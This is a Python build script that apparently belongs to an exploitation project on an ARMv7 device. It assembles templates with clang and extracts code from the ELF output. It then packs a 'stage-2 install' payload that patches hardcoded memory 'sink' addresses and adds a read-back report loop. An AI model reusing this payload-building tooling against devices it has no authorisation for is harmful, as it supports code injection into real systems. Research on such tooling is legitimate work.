#!/usr/bin/env python3
"""T-357a builder: stage-2 install variant writing sink #0's OWN original
word (no branch). Everything else identical to the stage-2 build.
Report loop included (stage-1-style read-back report)."""
import sys, os, json, struct, hashlib, subprocess, tempfile
sys.path.insert(0, 'scripts/analysis')
def sha(b): return hashlib.sha256(b).hexdigest()
def fail(m): print(f"BUILD FAIL: {m}"); sys.exit(2)
man354=json.loads(open('build/payloads/t354_manifest.json').read())
BUF_VA=int(man354['buf_va'],16); LAYOUTB_VA=0x40E4EF10; SPAN=0x1B0
SINKS=[(0,0x4043B580),(1,0x40508FB0),(2,0x405621D4),(3,0x404341C4),(4,0x404336D0),
(5,0x40433E98),(6,0x40433EE4),(7,0x4043BA24),(8,0x402294D4),(9,0x404323A4)]
tmpl=open('/tmp/t357_install_template.s').read()
report_loop=open('/tmp/report_loop.s').read()
def clang_asm(txt):
    with tempfile.TemporaryDirectory() as td:
        sp=os.path.join(td,'a.s'); op=os.path.join(td,'a.o')
        open(sp,'w').write(txt)
        r=subprocess.run(['clang','-target','armv7-none-eabi','-mcpu=cortex-a7','-marm','-c',sp,'-o',op],capture_output=True,text=True)
        if r.returncode!=0: fail(r.stderr)
        d=open(op,'rb').read()
    e_shoff=struct.unpack_from('<I',d,0x20)[0]
    e_shentsize,e_shnum,e_shstrndx=struct.unpack_from('<HHH',d,0x2E)
    secs=[]
    for i in range(e_shnum):
        off=e_shoff+i*e_shentsize
        name,typ,flags,addr,offset,size=struct.unpack_from('<IIIIII',d,off)
        secs.append((name,typ,addr,offset,size))
    strsec=secs[e_shstrndx]
    def nm(n): return d[strsec[3]+n:].split(b'\0')[0].decode()
    text=None; syms={}
    for i in range(e_shnum):
        off=e_shoff+i*e_shentsize
        name,typ,flags,addr,offset,size=struct.unpack_from('<IIIIII',d,off)
        if nm(name)=='.text': text=d[offset:offset+size]
    for i in range(e_shnum):
        off=e_shoff+i*e_shentsize
        name,typ,flags,addr,offset,size,link,info,align,entsize=struct.unpack_from('<IIIIIIIIII',d,off)
        if nm(name)=='.symtab':
            strsec2=secs[link]
            for j in range(size//16):
                so=offset+j*16
                sname,sval,ssize,sinfo,sother,sshndx=struct.unpack_from('<IIIBBH',d,so)
                if sname: syms[d[strsec2[3]+sname:].split(b'\0')[0].decode()]=sval
    return text,syms
for it in range(3):
    table_va=LAYOUTB_VA+1000+it*4 if it==0 else LAYOUTB_VA+code_len
    data_va=table_va+len(SINKS)*4
    txt=tmpl.replace('__BUF_VA__',hex(BUF_VA)).replace('__TABLE_VA__',hex(table_va)).replace('__DATA_VA__',hex(data_va))
    txt=txt.replace('__PATCH_COUNT__','1')
    txt=txt.replace('__REPORT_LOOP__', report_loop.replace('__TABLE_VA__',hex(table_va)).replace('__BUF_VA__',hex(BUF_VA)))
    txt=txt.replace('__AFTER_VERIFY__','rloop')
    code,syms=clang_asm(txt); code_len=len(code)
    if it>=1 and table_va==LAYOUTB_VA+code_len: break
img=bytearray(code)
for sid,va in SINKS: img+=struct.pack('<I',va)
img+=struct.pack('<3I',0,0,0)
if len(img)>SPAN: fail(f"357a image {len(img)}>{SPAN}")
open('build/payloads/t357_install_357a.bin','wb').write(bytes(img))
manifest={"trampoline_sha":man354['placement_sha'],"buffer_sha":man354['output_sha'],
"install357a_len":len(img),"install357a_sha":sha(bytes(img)),"install357a_code_len":code_len,
"install357a_table_va":hex(table_va),"install357a_data_va":hex(data_va),
"install357a_code_end_off":syms.get('$d',code_len),"buf_va":hex(BUF_VA),"cap":12}
open('build/payloads/t357_manifest.json','w').write(json.dumps(manifest,indent=1))
print(f"357a install {len(img)}B sha {sha(bytes(img))} code {code_len} table {table_va:#x}")
